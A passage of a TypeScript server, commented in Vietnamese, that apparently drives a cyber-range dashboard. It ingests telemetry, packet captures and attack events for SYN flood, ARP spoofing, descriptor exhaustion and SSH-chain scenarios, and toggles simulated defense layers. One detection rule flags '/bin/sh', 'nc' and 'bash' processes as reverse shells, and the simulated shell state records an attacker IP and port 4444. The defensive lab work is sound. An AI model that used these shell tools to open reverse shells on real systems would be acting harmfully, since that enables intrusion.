  // Tôn trọng Khiên Mạng L1: không cho phép arp_table từ host_agent ghi đè spoofed/mitm_active=true khi L1 đang BẬT
  if (Array.isArray(arp_table)) {
    applyHostArpTable(arp_table as ArpCacheEntry[], nowIso);
  }

  if (typeof metrics.tcp_established === 'number') socketMetrics.established = metrics.tcp_established;
  if (typeof metrics.tcp_syn_recv === 'number') {
    socketMetrics.syn_recv = metrics.tcp_syn_recv;
    recordSynHistory(socketMetrics.syn_recv);
  }
  if (typeof metrics.tcp_time_wait === 'number') socketMetrics.time_wait = metrics.tcp_time_wait;
  socketMetrics.source = 'host_agent';
  socketMetrics.last_updated = nowIso;

  if (typeof metrics.open_fds === 'number' || Boolean(metrics.hit_emfile)) {
    const incomingOpenFds =
      typeof metrics.open_fds === 'number' && Number.isFinite(metrics.open_fds)
        ? metrics.open_fds
        : osL7State.fd_metrics.open_fds;
    const hitEmfile = Boolean(metrics.hit_emfile);
    if (defense.l2Os) {
      updateFdMetrics(Math.min(incomingOpenFds, 180), 512);
    } else {
      const validMaxFds =
        typeof metrics.max_fds === 'number' && Number.isFinite(metrics.max_fds) && metrics.max_fds > 0
          ? metrics.max_fds
          : osL7State.fd_metrics.max_fds > 0
            ? osL7State.fd_metrics.max_fds
            : 1024;
      updateFdMetrics(
        hitEmfile ? Math.max(incomingOpenFds, validMaxFds) : incomingOpenFds,
        validMaxFds,
      );
      if (hitEmfile) {
        osL7State.fd_metrics.status = 'EXHAUSTED';
      }
    }
  }
  if (typeof metrics.process_count === 'number') {
    osL7State.fd_metrics.process_count = metrics.process_count;
  }

  const incomingSuspiciousShell =
    (Array.isArray(metrics.suspicious_processes) && metrics.suspicious_processes.length > 0) ||
    Boolean(reverse_shell && typeof reverse_shell === 'object' && reverse_shell.active);

  if (Array.isArray(metrics.suspicious_processes)) {
    if (defense.l2Os) {
      osL7State.suspicious_processes = [];
    } else {
      osL7State.suspicious_processes = metrics.suspicious_processes;
      const hasShell = metrics.suspicious_processes.some(
        (p: string) => p.includes('/bin/sh') || p.includes('nc') || p.includes('bash'),
      );
      if (hasShell && !osL7State.reverse_shell.active) {
        spawnReverseShellInTree(metrics.suspicious_processes.join(' -> '));
      }
    }
  }
  if (Array.isArray(pstree) && pstree.length > 0 && !(defense.l2Os && incomingSuspiciousShell)) {
    osL7State.pstree = pstree;
    osL7State.fd_metrics.process_count = countTreeProcesses(pstree);
  }
  if (reverse_shell && typeof reverse_shell === 'object') {
    if (defense.l2Os) {
      osL7State.reverse_shell = {
        ...osL7State.reverse_shell,
        active: false,
        spawned_at: null,
        shell_cmd: null,
        pid: null,
      };
    } else {
      osL7State.reverse_shell = {
        ...osL7State.reverse_shell,
        ...reverse_shell,
      };
    }
  }
  osL7State.last_updated = socketMetrics.last_updated;

  io.emit('NETWORK_STATE_UPDATE', {
    network_state: networkState,
    metrics: socketMetrics,
  });
  io.emit('OS_L7_STATE_UPDATE', {
    os_l7_state: osL7State,
    metrics: socketMetrics,
  });

  res.status(200).json({
    success: true,
    node: hostNode,
    metrics_updated: true,
    metrics: socketMetrics,
    network_state: networkState,
    os_l7_state: osL7State,
    rule_hits: hostRuleHits,
  });
});

/**
 * GET /api/telemetry/os
 * Trả về trạng thái giám sát HĐH & Tầng Ứng dụng L7 (Task W4-T1: pstree, reverse_shell, fd_metrics, l7_alerts)
 */
app.get('/api/telemetry/os', (_req: Request, res: Response) => {
  res.status(200).json({
    success: true,
    os_l7_state: osL7State,
    metrics: socketMetrics,
  });
});

/**
 * POST /api/telemetry/os
 * Cập nhật hoặc khôi phục trạng thái HĐH & L7 (Task W4-T1 / W4-T2)
 */
app.post('/api/telemetry/os', (req: Request, res: Response) => {
  const body = req.body || {};

  if (body.action === 'reset_os') {
    osL7State.pstree = createCleanProcessTree();
    osL7State.suspicious_processes = [];
    osL7State.reverse_shell = {
      active: false,
      spawned_at: null,
      shell_cmd: null,
      server_ip: config.nodes.target,
      hacker_ip: config.nodes.attacker,
      hacker_port: 4444,
      pid: null,
    };
    osL7State.fd_metrics = {
      open_fds: 42,
      max_fds: 1024,
      peak_fds: 42,
      status: 'NORMAL',
      suspicious_files: [],
      process_count: 4,
    };
    osL7State.last_updated = new Date().toISOString();
  } else if (body.action === 'spawn_reverse_shell' || body.reverse_shell_active === true) {
    spawnReverseShellInTree(
      typeof body.shell_cmd === 'string' ? body.shell_cmd : undefined,
      typeof body.hacker_port === 'number' ? body.hacker_port : 4444,
    );
  }

  if (typeof body.open_fds === 'number') {
    updateFdMetrics(
      body.open_fds,
      typeof body.max_fds === 'number' ? body.max_fds : undefined,
      typeof body.suspicious_file === 'string' ? body.suspicious_file : undefined,
    );
  }

  if (Array.isArray(body.pstree) && body.pstree.length > 0) {
    osL7State.pstree = body.pstree;
    osL7State.fd_metrics.process_count = countTreeProcesses(body.pstree);
  }

  io.emit('OS_L7_STATE_UPDATE', {
    os_l7_state: osL7State,
    metrics: socketMetrics,
  });

  res.status(200).json({
    success: true,
    os_l7_state: osL7State,
    metrics: socketMetrics,
  });
});

/**
 * POST /api/defense/toggle
 * Chuyển tiếp (proxy) lệnh bật/tắt khiên L1 (Network), L2 (OS) hoặc L3 (App) và đồng bộ hóa qua WebSocket (Task W5-T1)
 */
function applyLayerSideEffects(layer: 'l1' | 'l2', active: boolean) {
  if (layer === 'l1' && active) {
    // Khi bật Khiên Mạng L1 (Static ARP + iptables): giữ nguyên MAC thật trên LAN, khóa sạch ARP, tắt MitM và hạ SYN_RECV
    restoreCleanArpTable();
    if (socketMetrics.source !== 'host_agent') {
      socketMetrics.syn_recv = Math.min(socketMetrics.syn_recv, 12);
      recordSynHistory(socketMetrics.syn_recv);
    }
    io.emit('NETWORK_STATE_UPDATE', {
      network_state: networkState,
      metrics: socketMetrics,
    });
  } else if (layer === 'l2') {
    if (active) {
      // Khi bật Khiên HĐH L2 (tcp_syncookies=1, ulimit -n 512, cgroups, nologin): ngắt Reverse Shell & giới hạn FD
      osL7State.pstree = createCleanProcessTree();
      osL7State.suspicious_processes = [];
      osL7State.reverse_shell = {
        ...osL7State.reverse_shell,
        active: false,
        spawned_at: null,
        shell_cmd: null,
        pid: null,
      };
      osL7State.fd_metrics.max_fds = 512;
      osL7State.fd_metrics.process_count = 4;
      updateFdMetrics(Math.min(osL7State.fd_metrics.open_fds, 42), 512);
      if (socketMetrics.source !== 'host_agent') {
        socketMetrics.syn_recv = Math.min(socketMetrics.syn_recv, 24);
        recordSynHistory(socketMetrics.syn_recv);
      }
    } else {
      osL7State.fd_metrics.max_fds = 1024;
      updateFdMetrics(osL7State.fd_metrics.open_fds, 1024);
    }
    io.emit('OS_L7_STATE_UPDATE', {
      os_l7_state: osL7State,
      metrics: socketMetrics,
    });
  }
}

function broadcastDefense() {
  const payload = {
    defense_l3_state: defense.state,
    defense_l1_network: defense.l1Network,
    defense_l2_os: defense.l2Os,
    defense_layers: defense.getLayersState(),
    current_state: defense.currentState,
    proxied_to_target: defense.state !== null,
    updated_at: new Date().toISOString(),
  };
  io.emit('DEFENSE_TOGGLED', payload);
  return payload;
}

// Changes made in ElectroShop/Swagger must reach already connected dashboards.
let defensePollBusy = false;
let defensePollTicks = 0;
const defensePoll = setInterval(async () => {
  if (defensePollBusy || isResettingLab) return;
  defensePollBusy = true;
  defensePollTicks += 1;
  const previous = JSON.stringify(defense.currentState);
  try {
    await defense.read();
  } catch {
    /* null state is broadcast below */
  }
  try {
    const expiredRemoved = defense.pruneExpiredBlocklist();
    let blocklistChanged = expiredRemoved.length > 0;
    if (defensePollTicks % 3 === 0) {
      const synced = await defense.syncBlocklistFromTarget();
      if (synced) blocklistChanged = true;
    }
    if (blocklistChanged && !isResettingLab) {
      broadcastAutoMitigation();
    }
  } catch {
    // Ignore transient blocklist sync errors
  } finally {
    if (previous !== JSON.stringify(defense.currentState)) broadcastDefense();
    defensePollBusy = false;
  }
}, 1000);
defensePoll.unref();
server.on('close', () => clearInterval(defensePoll));

app.post('/api/defense/toggle', async (req: Request, res: Response) => {
  const { layer, enabled, flag } = req.body || {};
  if (layer !== undefined && !isDefenseLayerId(layer)) {
    res.status(400).json({
      success: false,
      message: 'layer must be one of: l1, l2, l3',
    });
    return;
  }
  if (enabled !== undefined && typeof enabled !== 'boolean') {
    res.status(400).json({ success: false, message: 'enabled must be boolean' });
    return;
  }
  if (flag !== undefined && !isDefenseSubFlag(flag)) {
    res.status(400).json({
      success: false,
      message: 'flag must be one of: anti_sqli, rate_limit, input_sanitization',
    });
    return;
  }

  // W5-T1 & F4-ALL: Bật/tắt độc lập Lớp Khiên Mạng (L1) hoặc Lớp Khiên Hệ điều hành (L2) & đồng bộ tới Máy 1 Defense Agent (:18080)
  if (layer === 'l1' || layer === 'l2') {
    const { active: newLayerState, agent_synced, agent_error } = await defense.setLayerAndSync(layer, enabled);
    applyLayerSideEffects(layer, newLayerState);
    broadcastDefense();
    const label = layer === 'l1' ? 'Khiên Mạng L1 (Static ARP & iptables)' : 'Khiên HĐH L2 (Syncookies, ulimit & nologin)';
    res.json({
      success: true,
      layer,
      agent_synced,
      ...(agent_error ? { agent_error } : {}),
      defense_l1_network: defense.l1Network,
      defense_l2_os: defense.l2Os,
      defense_l3_app: defense.state,
      defense_layers: defense.getLayersState(),
      current_state: defense.currentState,
      proxied_to_target: defense.state !== null,
      message: agent_error
        ? `${label} hiện đang: ${newLayerState ? 'BẬT (SECURED)' : 'TẮT (VULNERABLE)'} (Cảnh báo Agent: ${agent_error})`
        : `${label} hiện đang: ${newLayerState ? 'BẬT (SECURED)' : 'TẮT (VULNERABLE)'}`,
    });
    return;
  }

  try {
    await defense.change({ enabled, flag });
    broadcastDefense();
    res.json({
      success: true,
      layer: 'l3',
      defense_l1_network: defense.l1Network,
      defense_l2_os: defense.l2Os,
      defense_l3_app: defense.state,
      defense_layers: defense.getLayersState(),
      current_state: defense.currentState,
      proxied_to_target: true,
      message: `Khiên phòng thủ L3/L7 hiện đang: ${defense.state ? 'BẬT (SECURED)' : 'TẮT (VULNERABLE)'}`,
    });
  } catch {
    broadcastDefense();
    res.status(502).json({
      success: false,
      layer: 'l3',
      defense_l1_network: defense.l1Network,
      defense_l2_os: defense.l2Os,
      defense_l3_app: null,
      defense_layers: defense.getLayersState(),
      current_state: null,
      proxied_to_target: false,
      message: 'Không xác nhận được trạng thái từ Target. Hãy kiểm tra kết nối.',
    });
  }
});

app.get('/api/defense/status', async (_req: Request, res: Response) => {
  try {
    await defense.read();
    broadcastDefense();
    res.json({
      defense_l1_network: defense.l1Network,
      defense_l2_os: defense.l2Os,
      defense_l3_app: defense.state,
      defense_layers: defense.getLayersState(),
      current_state: defense.currentState,
      target_url: config.targetAppUrl,
      proxied_to_target: true,
    });
  } catch {
    broadcastDefense();
    res.status(502).json({
      defense_l1_network: defense.l1Network,
      defense_l2_os: defense.l2Os,
      defense_l3_app: null,
      defense_layers: defense.getLayersState(),
      current_state: null,
      proxied_to_target: false,
    });
  }
});

// Attack events are not HTTP logs. Preserve the worker evidence and run_id.
app.post('/api/events/attack', async (req: Request, res: Response) => {
  if (isResettingLab) {
    res.status(200).json({
      success: true,
      ignored_during_reset: true,
      message: 'Lab reset in progress; incoming attack event ignored.',
    });
    return;
  }
  const requestResetEpoch = labResetEpoch;
  const event = req.body;
  if (!validateAttack(event) || (event.event_type === 'WORKER_EVENT' && event.payload.run_id !== event.run_id)) {
    res.status(400).json({ success: false, message: 'Invalid attacker event v1' });
    return;
  }
  const existing = attackEvents.get(event.event_id);
  if (existing) {
    res.json({
      success: true,
      duplicate: true,
      event_id: event.event_id,
      status: 'PROCESSED_AND_BROADCASTED',
    });
    return;
  }
  // MIX-02: Validate & trích xuất metadata Mix TRƯỚC khi ghi attackEvents / cập nhật tracker
  let mixFromAtk: ReturnType<MixCampaignTracker['extractFromAttackEvent']> | null = null;
  try {
    mixFromAtk = mixCampaign.extractFromAttackEvent(event);
  } catch (err) {
    if (err instanceof MixValidationError) {
      res.status(400).json({ success: false, message: err.message });
      return;
    }
  }

  attackEvents.set(event.event_id, event);
  if (attackEvents.size > config.maxBufferSize) attackEvents.delete(attackEvents.keys().next().value!);
  lanHeartbeat.recordSighting('attacker_events');

  const p = (event.payload || {}) as Record<string, unknown>;
  const stepState = String(p.state || p.type || '').toUpperCase();
  const nowMs = Date.now();
  if (event.scenario === 'S3') {
    if (stepState === 'COMPLETED' || stepState === 'FAILED' || stepState === 'STOPPED' || stepState === 'RESULT') {
      activeS3Runs.delete(event.run_id);
      lastS3EndedAtMs = nowMs;
    } else {
      activeS3Runs.set(event.run_id, nowMs);
    }
  } else if (event.scenario === 'S1') {
    // EC-S1-01: Xóa ngay grace window của S3 khi có sự kiện S1 để không nuốt gói SSH đầu
    lastS3EndedAtMs = 0;
    if (stepState === 'COMPLETED' || stepState === 'FAILED' || stepState === 'STOPPED' || stepState === 'RESULT') {
      activeS1Runs.delete(event.run_id);
    } else {
      activeS1Runs.set(event.run_id, nowMs);
    }
  }

  if (mixFromAtk?.s1PhaseActivated) {
    lastS3EndedAtMs = 0;
  }
  if (mixFromAtk?.changed) {
    broadcastMixCampaign();
  }

  // Đánh giá Rule Engine & chạy Auto-Mitigation TRƯỚC khi cập nhật trạng thái S1/S2/S3/S5 để không bị race condition
  const atkRuleHit = detectionEngine.evaluateAttackEvent(event, defense.getLayersState());
  if (atkRuleHit) {
    await processRuleHitsWithAutoMitigation([atkRuleHit]);
  }
  await flushCorrelationEscalations();
  if (isResettingLab || requestResetEpoch !== labResetEpoch) {
    res.status(200).json({
      success: true,
      ignored_during_reset: true,
      message: 'Lab reset occurred during attack event processing; stale event discarded.',
    });
    return;
  }
  const atkPacket = detectionEngine.recordAttackEventPacket(
    event,
    defense.getLayersState(),
    atkRuleHit,
  );

  const resultObj = typeof p.result === 'object' && p.result !== null
    ? (p.result as Record<string, unknown>)
    : {};
  const isActiveOrDone =
    p.state === 'STARTING' ||
    p.state === 'RUNNING' ||
    p.type === 'progress' ||
    p.type === 'result' ||
    p.state === 'COMPLETED';
  const outcomeBlocked = resultObj.outcome === 'BLOCKED';

  if (event.scenario === 'S1') {
    const blocked = Boolean(defense.l2Os || outcomeBlocked);
    const isS1Terminal =
      stepState === 'COMPLETED' ||
      stepState === 'STOPPED' ||
      stepState === 'FAILED' ||
      stepState === 'RESULT';

    if (isS1Terminal) {
      // Khi phiên S1 đã đóng SSH / kết thúc / bị bấm Stop: tự tắt trạng thái active để
      // đường đỏ SSH CHAIN :22 và badge S1 SSH CHAIN ACTIVE không dính vĩnh viễn trên giao diện.
      if (osL7State.reverse_shell.active && osL7State.reverse_shell.kind === 'ssh_chain') {
        osL7State.reverse_shell = {
          ...osL7State.reverse_shell,
          active: false,
          spawned_at: null,
          shell_cmd: null,
          pid: null,
        };
        osL7State.suspicious_processes = [];
        if (socketMetrics.source !== 'host_agent') {
          osL7State.pstree = createCleanProcessTree();
          osL7State.fd_metrics.process_count = countTreeProcesses(osL7State.pstree);
        }
        osL7State.last_updated = new Date().toISOString();
      }
      if (isActiveOrDone) {
        updateKillChainStageFromTag('COMMAND_INJECTION', blocked, blocked ? 'L2_OS_KERNEL_SHIELD' : null);
        io.emit('KILL_CHAIN_UPDATE', { kill_chain: killChainState, defense_layers: defense.getLayersState() });
      }
      io.emit('OS_L7_STATE_UPDATE', { os_l7_state: osL7State, metrics: socketMetrics });
    } else if (isActiveOrDone) {
      if (!blocked && (p.state === 'RUNNING' || p.type === 'progress')) {
        spawnReverseShellInTree('ssh_chain -> remote command execution', 22, 'ssh_chain');
      }
      updateKillChainStageFromTag('COMMAND_INJECTION', blocked, blocked ? 'L2_OS_KERNEL_SHIELD' : null);
      io.emit('OS_L7_STATE_UPDATE', { os_l7_state: osL7State, metrics: socketMetrics });
      io.emit('KILL_CHAIN_UPDATE', { kill_chain: killChainState, defense_layers: defense.getLayersState() });
    }
  } else if (event.scenario === 'S2') {
    // Không hardcode SYN_RECV giả lập (95/+35) từ sự kiện Attacker.
    // Số liệu SYN_RECV thật đến từ host_agent (/api/telemetry/host) và tốc độ SYN/s thật đến từ packet sniffer (/api/telemetry/packets).
    if (p.state === 'STARTING' || p.state === 'RUNNING' || p.type === 'progress') {
      const blocked = Boolean(defense.l1Network || defense.l2Os || outcomeBlocked);
      const shield = defense.l1Network ? 'L1_NETWORK_SHIELD' : defense.l2Os ? 'L2_OS_KERNEL_SHIELD' : null;
      updateKillChainStageFromTag('SYN_FLOOD', blocked, shield);
      io.emit('KILL_CHAIN_UPDATE', { kill_chain: killChainState, defense_layers: defense.getLayersState() });
    }
  } else if (event.scenario === 'S3') {
    // Đồng bộ đồng hồ File Descriptors (lsof) theo số đo thực tế từ S3 — tôn trọng Khiên L2 OS
    const measurements = typeof p.measurements === 'object' && p.measurements !== null
      ? (p.measurements as Record<string, unknown>)
      : {};
    const resultMeasurements = typeof resultObj.measurements === 'object' && resultObj.measurements !== null
      ? (resultObj.measurements as Record<string, unknown>)
      : {};

    if (isActiveOrDone) {
      const blocked = Boolean(defense.l2Os || outcomeBlocked);
      const hasLiveHostAgent = socketMetrics.source === 'host_agent';
      const opened = typeof resultMeasurements.opened_fds === 'number'
        ? resultMeasurements.opened_fds
        : typeof measurements.requested_fds === 'number'
          ? measurements.requested_fds
          : typeof p.opened_count === 'number'
            ? p.opened_count
            : typeof p.max_fds === 'number'
              ? p.max_fds
              : null;
      const limitVal = typeof resultMeasurements.soft_limit === 'number'
        ? resultMeasurements.soft_limit
        : typeof p.soft_limit === 'number'
          ? p.soft_limit
          : osL7State.fd_metrics.max_fds;
      const hitEmfile = Boolean(resultMeasurements.hit_emfile);
      const fdNote = hitEmfile
        ? `EMFILE reached (opened=${opened ?? limitVal} / soft_limit=${limitVal})`
        : opened !== null
          ? `/dev/null (S3 probe: ${opened} FDs)`
          : undefined;

      if (hasLiveHostAgent) {
        // Khi host_agent đang báo số đo thật từ /proc/<pid>/fd trên Target:
        // Không ghi đè open_fds bằng requested_fds (lúc mở đầu) hay opened_fds tổng kết (lúc result/COMPLETED)
        // để đồng hồ phản ánh mượt đúng thực tế (ví dụ 26 -> 131 -> 26), tránh cú giật ma 26 -> 128 -> 26.
        if (fdNote && !blocked && !osL7State.fd_metrics.suspicious_files.includes(fdNote)) {
          osL7State.fd_metrics.suspicious_files.push(fdNote);
          if (osL7State.fd_metrics.suspicious_files.length > 8) {
            osL7State.fd_metrics.suspicious_files.shift();
          }
          osL7State.last_updated = new Date().toISOString();
        }
      } else if (blocked) {
        updateFdMetrics(Math.min(180, osL7State.fd_metrics.open_fds + 24), 512);
      } else {
        const effectiveOpen = hitEmfile
          ? (opened ?? limitVal)
          : opened !== null
            ? opened
            : osL7State.fd_metrics.open_fds;
        updateFdMetrics(effectiveOpen, limitVal, fdNote);
        if (hitEmfile) {
          osL7State.fd_metrics.status = 'EXHAUSTED';
        } else if (opened !== null && opened >= 32 && osL7State.fd_metrics.status === 'NORMAL') {
          osL7State.fd_metrics.status = 'WARNING';
        }
      }
      updateKillChainStageFromTag('FD_EXHAUSTION', blocked, blocked ? 'L2_OS_KERNEL_SHIELD' : null);
      io.emit('OS_L7_STATE_UPDATE', { os_l7_state: osL7State, metrics: socketMetrics });
      io.emit('KILL_CHAIN_UPDATE', { kill_chain: killChainState, defense_layers: defense.getLayersState() });
    }
  } else if (event.scenario === 'S5' && event.execution_mode !== 'real') {
    // Real S5 send/cleanup events do not prove a remote ARP cache change.
    // Actual packets and host ARP telemetry update the network state separately.
    const cleanupPending =
      typeof p.cleanup_pending === 'boolean'
        ? p.cleanup_pending
        : typeof resultObj.cleanup_pending === 'boolean'
          ? resultObj.cleanup_pending
          : undefined;
    const isS5StoppedOrCleaned =
      stepState === 'STOPPED' ||
      ((stepState === 'COMPLETED' || stepState === 'RESULT' || stepState === 'FAILED') &&
        cleanupPending === false);

    if (isS5StoppedOrCleaned) {
      // EC-S5-02: Tự gỡ trạng thái MITM và khôi phục bảng ARP sạch khi S5 dừng/hoàn tất dọn dẹp
      restoreCleanArpTable(new Date().toISOString());
      if (isActiveOrDone) {
        const blocked = Boolean(defense.l1Network || outcomeBlocked);
        updateKillChainStageFromTag('ARP_SPOOF', blocked, blocked ? 'L1_NETWORK_SHIELD' : null);
        io.emit('KILL_CHAIN_UPDATE', { kill_chain: killChainState, defense_layers: defense.getLayersState() });
      }
      io.emit('NETWORK_STATE_UPDATE', { network_state: networkState, metrics: socketMetrics });
    } else if (isActiveOrDone) {
      const blocked = Boolean(defense.l1Network || outcomeBlocked);
      if (!blocked && p.peer_binding === 'MISMATCH') {
        poisonArpCache();
      } else if (defense.l1Network) {
        restoreCleanArpTable(new Date().toISOString());
      }
      updateKillChainStageFromTag('ARP_SPOOF', blocked, blocked ? 'L1_NETWORK_SHIELD' : null);
      io.emit('NETWORK_STATE_UPDATE', { network_state: networkState, metrics: socketMetrics });
      io.emit('KILL_CHAIN_UPDATE', { kill_chain: killChainState, defense_layers: defense.getLayersState() });
    }
  }

  if (atkPacket) {
    io.emit('PACKET_CAPTURE_UPDATE', {
      packets: [atkPacket],
      packet_stats: detectionEngine.getPacketStats(),
    });
  }

  io.emit('ATTACK_EVENT', event);
  res.json({
    success: true,
    duplicate: false,
    event_id: event.event_id,
    status: 'PROCESSED_AND_BROADCASTED',
    rule_hit: atkRuleHit,
  });
});

app.get('/api/events/attack', (req: Request, res: Response) => {
  const events = [...attackEvents.values()].filter(event => !req.query.run_id || event.run_id === req.query.run_id);
  res.json({ count: events.length, capacity: config.maxBufferSize, events });
});

// ==========================================
// F2-T1: LIVE PACKET CAPTURE & DETECTION RULES ENGINE APIs
// ==========================================

/**
 * POST /api/telemetry/packets
 * Nhận gói tin thật (đơn lẻ hoặc batch { packets: [...] }) từ Live Packet Sniffer Agent (TV2 Scapy/tcpdump/libpcap)
 * Quy trình: Đọc (Capture) -> Phân tích (Detection Rules Engine) -> Đánh chặn (OBSERVED / FLAGGED / DROPPED)
 */
app.post('/api/telemetry/packets', async (req: Request, res: Response) => {
  if (isResettingLab) {
    res.status(200).json({
      success: true,
      ignored_during_reset: true,
      message: 'Lab reset in progress; incoming packet batch ignored.',
    });
    return;
  }
  const requestResetEpoch = labResetEpoch;
  const body = req.body;
  const rawList: Partial<CapturedPacketEvent>[] = Array.isArray(body?.packets)
    ? body.packets
    : Array.isArray(body)
      ? body
      : body && typeof body === 'object'
        ? [body]
        : [];

  if (rawList.length === 0) {
    res.status(400).json({
      success: false,
      message: 'Payload gói tin trống. Gửi 1 đối tượng CapturedPacketEvent hoặc { packets: [...] }.',
    });
    return;
  }

  lanHeartbeat.recordSighting('target_packet_sniffer');
  const acceptedPackets: CapturedPacketEvent[] = [];
  const generatedHits: DetectionRuleHitEvent[] = [];
  const errors: string[] = [];

  const suppressSshRule = isS3SuppressingSshPackets();
  const whitelistIps = defense.getAutoMitigationState().whitelist_ips;
  const expectedMacByIp: Record<string, string> = {};
  for (const entry of networkState.arp_table) {
    if (entry.ip && entry.expected_mac) {
      expectedMacByIp[entry.ip] = entry.expected_mac;
    }
  }
  for (const item of rawList.slice(0, 100)) {
    try {
      const defenseState = defense.getLayersState();
      const srcIpBlocked = typeof item?.src_ip === 'string' && defense.isIpBlocked(item.src_ip);
      const normalizedItem: Partial<CapturedPacketEvent> =
        srcIpBlocked && item.verdict !== 'DROPPED'
          ? {
              ...item,
              verdict: 'DROPPED',
              blocked_by_layer: item.blocked_by_layer || 'L1_NETWORK',
            }
          : item;

      const result = detectionEngine.ingestCapturedPacket(normalizedItem, defenseState, config.nodes, {
        suppressSshRule,
        whitelistIps,
        expectedMacByIp,
      });
      acceptedPackets.push(result.packet);
      if (result.rule_hit) {
        generatedHits.push(result.rule_hit);
      }
    } catch (err) {
      errors.push(err instanceof Error ? err.message : 'Invalid packet payload');
    }
  }

  if (acceptedPackets.length === 0) {
    res.status(400).json({
      success: false,
      message: errors[0] || 'Không có gói tin hợp lệ nào trong payload.',
      errors,
    });
    return;
  }

  // BF-01: Chạy và chờ Auto-Mitigation TRƯỚC khi phát UI & trả response để đồng bộ verdict/thống kê DROPPED
  if (generatedHits.length > 0) {
    const mitigationResult = await processRuleHitsWithAutoMitigation(generatedHits);
    if (isResettingLab || requestResetEpoch !== labResetEpoch) {
      res.status(200).json({
        success: true,
        ignored_during_reset: true,
        message: 'Lab reset occurred during packet batch processing; stale batch discarded.',
      });
      return;
    }
    if (mitigationResult.anyTriggered) {
      let firstMitigatedIdx = acceptedPackets.length;
      const packetIndexById = new Map<string, number>();
      acceptedPackets.forEach((pkt, idx) => packetIndexById.set(pkt.packet_id, idx));

      for (const hit of generatedHits) {
        if (hit.mitigation_applied === 'NONE' || !hit.packet_id) continue;
        const idx = packetIndexById.get(hit.packet_id);
        if (idx !== undefined) {
          if (idx < firstMitigatedIdx) firstMitigatedIdx = idx;
          detectionEngine.markPacketDropped(acceptedPackets[idx], hit.defense_layer);
        }
      }

      const synShieldEnabled =
        mitigationResult.enabledShields.has('l1') || mitigationResult.enabledShields.has('l2');
      const synShieldLayer = mitigationResult.enabledShields.has('l1') ? 'L1_NETWORK' : 'L2_OS';

      for (let i = firstMitigatedIdx; i < acceptedPackets.length; i++) {
        const pkt = acceptedPackets[i];
        if (pkt.verdict === 'DROPPED') continue;
        const isIpNowBlocked =
          mitigationResult.blockedIps.has(pkt.src_ip) || defense.isIpBlocked(pkt.src_ip);
        const isSynOnly =
          pkt.protocol === 'TCP' &&
          Array.isArray(pkt.tcp_flags) &&
          pkt.tcp_flags.includes('SYN') &&
          !pkt.tcp_flags.includes('ACK');

        if (isIpNowBlocked) {
          detectionEngine.markPacketDropped(pkt, pkt.blocked_by_layer || 'L1_NETWORK');
        } else if (isSynOnly && synShieldEnabled) {
          detectionEngine.markPacketDropped(pkt, synShieldLayer);
        } else if (pkt.verdict === 'FLAGGED' && pkt.matched_rule_id) {
          const rule = detectionEngine.getRule(pkt.matched_rule_id);
          const layerId =
            rule?.defense_layer === 'L1_NETWORK'
              ? 'l1'
              : rule?.defense_layer === 'L2_OS'
                ? 'l2'
                : rule?.defense_layer === 'L3_APP'
                  ? 'l3'
                  : null;
          if (rule && layerId && mitigationResult.enabledShields.has(layerId)) {
            detectionEngine.markPacketDropped(pkt, rule.defense_layer);
          }
        }
      }
    }
  }

  await flushCorrelationEscalations();
  if (isResettingLab || requestResetEpoch !== labResetEpoch) {
    res.status(200).json({
      success: true,
      ignored_during_reset: true,
      message: 'Lab reset occurred during packet batch processing; stale batch discarded.',
    });
    return;
  }

  io.emit('PACKET_CAPTURE_UPDATE', {
    packets: acceptedPackets,
    packet_stats: detectionEngine.getPacketStats(),
  });

  // EC-S5-01 & EC-S5-03: Cập nhật bảng ARP khi bắt gói ARP REPLY thật giả mạo IP Target/Client (chỉ khi Khiên L1 TẮT)
  let arpStateChanged = false;
  const arpUpdateNowIso = new Date().toISOString();
  for (const pkt of acceptedPackets) {
    // Học MAC thật của Attacker từ gói ARP hợp lệ (không bị đánh dấu L1-ARP-001 / spoofed)
    if (
      pkt.protocol === 'ARP' &&
      pkt.src_ip === config.nodes.attacker &&
      pkt.matched_rule_id !== 'L1-ARP-001' &&
      !pkt.metadata?.spoofed &&
      pkt.verdict === 'OBSERVED'
    ) {
      if (learnNodeBaselineMac(pkt.src_ip, pkt.src_mac, pkt.iface, arpUpdateNowIso)) {
        arpStateChanged = true;
      }
      continue;
    }
    if (pkt.protocol === 'ARP' && pkt.arp_opcode === 'REPLY' && pkt.matched_rule_id === 'L1-ARP-001') {
      if (defense.l1Network) {
        restoreCleanArpTable(arpUpdateNowIso);
        arpStateChanged = true;
      } else {
        const idx = networkState.arp_table.findIndex(
          (entry) => entry.ip === pkt.src_ip && entry.role !== 'HACKER',
        );
        if (idx >= 0) {
          networkState.arp_table[idx] = {
            ...networkState.arp_table[idx],
            mac: pkt.src_mac || getBaselineMac(config.nodes.attacker, DEFAULT_MACS.attacker),
            spoofed: true,
            updated_at: arpUpdateNowIso,
          };
          networkState.mitm_active = true;
          networkState.last_updated = arpUpdateNowIso;
          arpStateChanged = true;
        } else if (pkt.metadata?.spoofed) {
          poisonArpCache(pkt.src_mac || getBaselineMac(config.nodes.attacker, DEFAULT_MACS.attacker));
          arpStateChanged = true;
        }
      }
    }
  }

  // Tính tốc độ gói TCP SYN thật (không có ACK) mỗi giây theo timestamp bắt gói thật (không dùng giờ server nhận batch)
  let capturedSynCount = 0;
  const ingestNowMs = Date.now();
  const synBySecond = new Map<number, { total: number; dropped: number; maxMs: number }>();
  for (const pkt of acceptedPackets) {
    if (
      pkt.protocol === 'TCP' &&
      Array.isArray(pkt.tcp_flags) &&
      pkt.tcp_flags.includes('SYN') &&
      !pkt.tcp_flags.includes('ACK')
    ) {
      capturedSynCount += 1;
      const parsedMs = typeof pkt.timestamp === 'string' ? Date.parse(pkt.timestamp) : NaN;
      const pktMs = Number.isFinite(parsedMs) && parsedMs <= ingestNowMs + 2000 ? parsedMs : ingestNowMs;
      const pktSec = Math.floor(pktMs / 1000);
      const bucket = synBySecond.get(pktSec) || { total: 0, dropped: 0, maxMs: pktMs };
      bucket.total += 1;
      if (pkt.verdict === 'DROPPED') bucket.dropped += 1;
      if (pktMs > bucket.maxMs) bucket.maxMs = pktMs;
      synBySecond.set(pktSec, bucket);
    }
  }
  if (capturedSynCount > 0) {
    const orderedSeconds = [...synBySecond.keys()].sort((a, b) => a - b);
    for (const sec of orderedSeconds) {
      const bucket = synBySecond.get(sec)!;
      recordCapturedSynPackets(bucket.total, bucket.dropped, bucket.maxMs);
    }
  }
  if (capturedSynCount > 0 || arpStateChanged) {
    io.emit('NETWORK_STATE_UPDATE', {
      network_state: networkState,
      metrics: socketMetrics,
    });
  }

  res.status(200).json({
    success: true,
    ingested_count: acceptedPackets.length,
